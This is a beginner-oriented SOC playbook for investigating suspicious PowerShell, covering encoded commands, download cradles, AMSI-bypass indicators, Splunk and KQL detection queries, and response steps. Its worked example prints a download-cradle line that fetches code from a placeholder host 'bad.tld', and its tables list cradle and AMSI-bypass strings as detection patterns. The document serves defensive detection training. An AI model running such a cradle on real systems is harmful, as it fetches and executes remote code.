# Suspicious PowerShell Execution — Beginner-Ready Investigation Playbook

**In one sentence:** PowerShell ran in a way real admins rarely do — encoded, hidden, or
downloading-and-running code from the internet — which is one of the most common ways attackers
operate *without dropping a file*.

This guide explains every term and every query line for a first-week analyst, while keeping the
depth (script-block logging, AMSI bypass, download cradles, the parent-process chain) an
experienced analyst needs.

- **ATT&CK:** T1059.001 (Command and Scripting Interpreter: PowerShell); often with T1027
  (Obfuscation), T1105 (Ingress Tool Transfer), T1562.001 (Impair Defenses / AMSI bypass)
- **Tools:** PowerShell Operational log, Windows Security log, Sysmon, Splunk (SPL), Sentinel (KQL)

---

## Part A — The words you must know first

| Word | Plain-English meaning |
|------|-----------------------|
| **PowerShell** | A powerful built-in Windows scripting tool. Admins use it for everything — which is exactly why attackers hide inside it ("living off the land"). |
| **Encoded command** | A command turned into Base64 text so it's unreadable at a glance. Run with `-enc` or `-EncodedCommand`. Attackers use it to hide intent. |
| **Download cradle** | A one-line PowerShell command that downloads code from the internet and runs it straight in memory — no file saved to disk. |
| **IEX (`Invoke-Expression`)** | A PowerShell command that runs a text string as code. Core to most cradles. |
| **Fileless** | An attack that runs in memory without writing a program to disk, so there's no file for antivirus to scan. |
| **AMSI** | The Antimalware Scan Interface — a Windows feature that lets antivirus inspect scripts *as they run*. Attackers try to disable ("bypass") it. |
| **Script block logging** | A PowerShell logging feature that records the **actual script content** as it runs — even when it was encoded. **Your single best log for this alert.** |
| **Parent process** | What launched PowerShell. Launched by an admin console = normal. Launched by Word, Outlook, or `mshta` = very suspicious. |

**The key idea:** attackers encode PowerShell so you can't read it in the command line. But
**script block logging (Event 4104) records the *decoded* content as it actually runs** — the
encoding doesn't hide it from this log. That's the detail that cracks most of these cases.

---

## Part B — How to read the queries

New keywords for this topic:

| Keyword (SPL / KQL) | Meaning |
|---------------------|---------|
| `EventCode=4104` / `EventID == 4104` | PowerShell **script block** log — the decoded script content |
| `EventCode=4103` | PowerShell **module** log — commands invoked |
| `ScriptBlockText` | the field holding the actual script text |
| `CommandLine` | the raw command used to start PowerShell (where `-enc` shows) |
| `has_any (...)` / `IN (...)` | "contains any of these suspicious strings" |

---

## Part C — 60-second triage

1. **What launched PowerShell?** The parent process. `outlook.exe` or `winword.exe` →
   `powershell.exe` is the phishing chain. An admin console is usually fine.
2. **Is it encoded or hidden?** Look for `-enc` / `-EncodedCommand` (encoded) and `-w hidden` /
   `-WindowStyle Hidden` (invisible window) — both are attacker favourites.
3. **Does it download and run?** Look for `DownloadString`, `DownloadFile`, `Net.WebClient`,
   `Invoke-WebRequest`, `IEX` — a download cradle.
4. **Decode the encoded part** (safely — decode text, never run it) and read what it actually does.
5. **Is AMSI being disabled?** Strings like `amsiInitFailed` or `AmsiUtils` mean they're blinding
   the antivirus.
6. **What happened next?** Network connections, new processes, files written.

**Escalate immediately if:** PowerShell was launched by an Office app or email client; **or** it's
an encoded command that decodes to a download cradle; **or** there are AMSI-bypass strings.

### A worked example

| Time | Event | Detail |
|------|-------|--------|
| 09:02 | 4688 / Sysmon 1 | `outlook.exe` → `powershell.exe -w hidden -enc SQBFAFgA...` |
| 09:02 | **4104 (script block)** | decoded: `IEX (New-Object Net.WebClient).DownloadString('http://bad.tld/p')` |
| 09:03 | Sysmon 3 | `powershell.exe` connects to `bad.tld` |

The command line only shows the *encoded* blob — unreadable. But **Event 4104 shows the decoded
content**: a download cradle pulling code from the internet. Parent = Outlook = it came from a
phishing email. That's a confirmed malicious chain.

### Key fields to collect

| Field | Why |
|-------|-----|
| Computer + user | scope and whose session |
| Parent process | the initial-access clue (Office/email = phishing) |
| Full command line | shows `-enc`, `-w hidden`, flags |
| Decoded script (from 4104) | what it *actually* does |
| Any URL / IP it contacted | the download source or C2 |
| Files written / processes spawned | the payload |

---

## Part D — What is happening, and why it matters

PowerShell is trusted, built-in, and extremely capable — so attackers love it. They can download
and run malware entirely **in memory** (fileless), so nothing lands on disk for antivirus to catch.
They hide the command by **encoding** it, and they try to **disable AMSI** so the antivirus can't
inspect the script as it runs.

This matters because PowerShell abuse appears at almost every stage of an intrusion — initial
execution from a phishing document, downloading the next tool, dumping credentials, moving
laterally. Catching suspicious PowerShell early often catches the whole attack early.

**Three logging levels you need enabled** (this is important — without them you're half-blind):
- **Event 4688 / Sysmon 1** — process creation, shows the command line and parent.
- **Event 4103** — module logging, shows commands invoked.
- **Event 4104** — **script block logging**, shows the decoded script content. This is the most
  valuable, because it defeats encoding.

---

## Part E — Which logs tell you what

| Log / Event | What it shows | Why it matters |
|-------------|---------------|----------------|
| **PowerShell 4104** (script block) | the **decoded** script content | **the key log** — beats encoding |
| **PowerShell 4103** (module) | commands/modules invoked | extra context |
| **Windows 4688 / Sysmon 1** | PowerShell started, command line, parent | the `-enc` flag and the initial-access parent |
| **Sysmon 3** | network connections from PowerShell | the download / C2 |
| **Sysmon 11** | files PowerShell wrote | a dropped payload |

---

## Part F — The red-flag strings (what to search for)

These are the patterns that make PowerShell suspicious. Learn them on sight:

| Category | Strings to look for |
|----------|---------------------|
| **Encoding** | `-enc`, `-EncodedCommand`, `FromBase64String`, `-e ` |
| **Hidden / evasive** | `-w hidden`, `-WindowStyle Hidden`, `-NoP`/`-NoProfile`, `-ExecutionPolicy Bypass` |
| **Download cradle** | `DownloadString`, `DownloadFile`, `Net.WebClient`, `Invoke-WebRequest`, `IWR`, `IEX`, `Invoke-Expression` |
| **AMSI bypass** | `amsiInitFailed`, `AmsiUtils`, `System.Management.Automation.AmsiUtils` |
| **In-memory / reflection** | `Reflection.Assembly`, `Assembly.Load`, `[System.Convert]` |

A single flag isn't proof (admins use `-NoProfile` too). But **encoding + hidden window + a
download cradle together** is the fingerprint of an attack.

---

## Part G — How to investigate, step by step

1. **Read the command line** (4688/Sysmon 1) — note the flags and the parent process.
2. **Pull the script block log** (4104) for that session — this gives you the *decoded* content
   even if the command line was encoded.
3. **Decode any Base64 safely** (decode to text only; never execute it) and read what it does.
4. **Check the parent chain** — Office/email parent = phishing origin.
5. **Follow the network** (Sysmon 3) — what did it download or connect to?
6. **Check for follow-on** — files written, new processes, credential access.

### Query 1 — Splunk: suspicious PowerShell command lines

```
index=sysmon EventCode=1 Image="*\\powershell.exe"
    (CommandLine="*-enc*" OR CommandLine="*-EncodedCommand*" OR CommandLine="*-w hidden*"
     OR CommandLine="*DownloadString*" OR CommandLine="*Net.WebClient*" OR CommandLine="*IEX*")
| table _time, Computer, User, ParentImage, CommandLine
| sort - _time
```
**Line by line:** search process-creation events for PowerShell; keep those whose command line
contains any red-flag string; show the time, host, user, **parent**, and command. **Read it:** the
`ParentImage` column is critical — if it's `outlook.exe` or `winword.exe`, this is a phishing
chain.

### Query 2 — Splunk: the decoded script content (script block logging)

```
index=powershell source="XmlWinEventLog:Microsoft-Windows-PowerShell/Operational" EventCode=4104
    (ScriptBlockText="*DownloadString*" OR ScriptBlockText="*Net.WebClient*"
     OR ScriptBlockText="*IEX*" OR ScriptBlockText="*amsiInitFailed*" OR ScriptBlockText="*FromBase64String*")
| table _time, Computer, UserID, ScriptBlockText
| sort - _time
```
**Plain meaning:** Event 4104 holds the **decoded** script. Even if the attacker encoded their
command, this log shows what it actually ran. We search the decoded text (`ScriptBlockText`) for
download-cradle and AMSI-bypass patterns. **This is the query that beats obfuscation.**

### Query 3 — Sentinel (KQL): suspicious PowerShell

```
DeviceProcessEvents
| where TimeGenerated > ago(24h)
| where FileName =~ "powershell.exe"
| where ProcessCommandLine has_any ("-enc","-EncodedCommand","-w hidden","DownloadString",
                                     "Net.WebClient","IEX","FromBase64String","amsiInitFailed")
| project TimeGenerated, DeviceName, AccountName, ProcessCommandLine,
          InitiatingProcessFileName, InitiatingProcessParentFileName
| sort by TimeGenerated desc
```
**Plain meaning:** the KQL version — PowerShell processes whose command line contains any red-flag
string, showing the parent so you can spot the phishing origin.

### Query 4 — Sentinel (KQL): decoded script content

```
// requires PowerShell script-block logging forwarded to the workspace
Event
| where TimeGenerated > ago(24h)
| where Source == "Microsoft-Windows-PowerShell" and EventID == 4104
| where RenderedDescription has_any ("DownloadString","Net.WebClient","IEX","amsiInitFailed","FromBase64String")
| project TimeGenerated, Computer, RenderedDescription
| sort by TimeGenerated desc
```
**Plain meaning:** search the decoded script-block text for malicious patterns. (Exact field names
depend on how the log is ingested — `RenderedDescription` or a parsed `ScriptBlockText` field.)

*(Field and index names vary by environment and how PowerShell logging is forwarded — confirm
yours. Script-block logging must be *enabled* via Group Policy for Event 4104 to exist at all.)*

---

## Part H — Threat intelligence

- **The decoded URL/IP** — check the download source against reputation (VirusTotal, URLScan,
  AbuseIPDB). A newly registered domain or known-bad host confirms it fast.
- **Any dropped file's hash** — look it up.
- **Remember:** the *technique* can be malicious even if the destination looks clean — a download
  cradle to an unknown host is suspicious regardless of reputation.

---

## Part I — Verdict: benign or malicious?

| Clue | Leans benign | Leans malicious |
|------|--------------|-----------------|
| Parent process | admin console, management agent, scheduled task | Word, Excel, Outlook, mshta, wscript |
| Encoding | none; readable admin command | `-enc` hiding the real command |
| Window | normal | `-w hidden` (invisible) |
| Behaviour | local admin tasks | downloads and runs code from the internet |
| AMSI | untouched | `amsiInitFailed` / AMSI-bypass strings |
| Decoded content (4104) | ordinary admin script | cradle, reflection, credential access |
| Repetition | same command daily from a known task path (baseline) | one-off, from a user session |

---

## Part J — Common mistakes people make (and how to avoid them)

- **Reading only the command line and giving up because it's encoded.** The raw `-enc` blob is
  unreadable — but **Event 4104 has the decoded version.** *Fix:* always pull script block logging.
- **Not checking the parent process.** Encoded PowerShell from an *admin console* might be a
  legitimate (if sloppy) script; the same command from *Outlook* is an attack. *Fix:* the parent
  decides context — always look.
- **Alerting on a single flag.** `-NoProfile` or `-ExecutionPolicy Bypass` alone fires constantly
  on legit admin scripts and buries you in noise. *Fix:* alert on **combinations** (encoding +
  hidden + cradle), not one flag.
- **Assuming "no file = nothing happened."** Fileless attacks never touch disk. *Fix:* trust the
  PowerShell logs and network events, not just file/AV events.
- **Running the decoded payload to "see what it does."** Never execute it. *Fix:* decode to text
  only, read it, and detonate only in an isolated sandbox if you must.
- **Ignoring AMSI-bypass strings.** If AMSI was disabled, your antivirus went blind for the rest of
  that session — that's a serious escalation, not a footnote.

---

## Part K — How to level up your detection logic

- **Detect the decoded behaviour, not the encoding.** Alerting on `-enc` alone is noisy (admins
  use it). Alerting on **4104 script-block text containing a download cradle or AMSI bypass** is
  sharp, because that's the actual malicious behaviour.
- **Combine signals.** `powershell.exe` with an Office/email **parent** + a network connection
  (Sysmon 3) within seconds is a high-confidence chain — far better than any single event.
- **Baseline your admins.** Learn which encoded/scheduled PowerShell is normal in your environment
  and suppress it precisely, so the real anomalies stand out.
- **Watch for AMSI tampering specifically** — it's a strong, relatively rare signal that someone is
  actively evading defenses.
- **Require script-block logging everywhere.** A detection is only as good as the log; without 4104
  enabled, encoded attacks are nearly invisible. Pushing to enable it is itself a detection
  improvement.

---

## Part L — Response checklist

**Contain**
- [ ] Isolate the host (PowerShell may have active network/C2 connections).
- [ ] If credentials or a reverse shell were involved, treat the host's accounts as exposed.

**Eradicate / investigate**
- [ ] Identify and remove anything the script downloaded or dropped; remove persistence.
- [ ] If AMSI was bypassed, assume the AV missed other activity in that session — investigate it
      fully.

**Recover**
- [ ] Rebuild the host if fileless malware or hands-on-keyboard activity occurred.
- [ ] Reset exposed credentials.

**Preserve evidence**
- [ ] Export the 4104/4103 events (the decoded scripts) and the command line — this is your
      strongest evidence. Record the timeline (chain of custody).

**Improve the detection**
- [ ] Deploy the 4104-based behaviour rule (cradle / AMSI bypass in decoded text) and the
      Office-parent + network correlation above. Ensure script-block logging is enabled fleet-wide.

---

## Part M — Quick reference

| Question | Splunk / Windows | Sentinel (KQL) |
|----------|------------------|----------------|
| Suspicious command line? | Sysmon 1 / 4688, `CommandLine` has `-enc` etc. | `DeviceProcessEvents` `has_any(...)` |
| Decoded script content? | `EventCode=4104`, `ScriptBlockText` | `Event` EventID 4104 |
| What launched it? | `ParentImage` | `InitiatingProcessParentFileName` |
| Did it download? | Sysmon 3 network | `DeviceNetworkEvents` |
| AMSI bypass? | `ScriptBlockText="*amsiInitFailed*"` | same |
| Key logs to enable | 4104, 4103, 4688 | same |
| ATT&CK | T1059.001 | T1059.001 |

---

## Part N — Practise this in your own lab

With script-block logging enabled (via Group Policy) and Sysmon running, open PowerShell and run a
**harmless** encoded command (e.g. an encoded `Write-Host "hello"`), then confirm Event 4104 shows
the *decoded* text. Then run a benign "download a text file and print it" one-liner and watch the
command line, 4104, and Sysmon 3 line up. You'll see for yourself how 4104 defeats encoding — the
single most important lesson for this alert.

---

## Credits & Acknowledgements

The writing here is my own, built from lab work and verified against these public sources, which I
gratefully acknowledge:

- **MITRE ATT&CK** — T1059.001 (PowerShell), T1027 (Obfuscation), T1562.001 (AMSI bypass).
- **Splunk Threat Research** — the PowerShell detections release and Event 4104 guidance.
- **TrustedSec** — "Building a Detection Foundation" series, for the three-pillar logging model (4103/4104/4688).
- **Microsoft Learn / Sumo Logic** — PowerShell logging configuration and event meanings.
- **CyberDefenders** — the encoded-PowerShell SOC playbook, for the red-flag flag combinations.

An original work for learning and portfolio use; not affiliated with or endorsed by any source above.

---

## Optional deeper reference

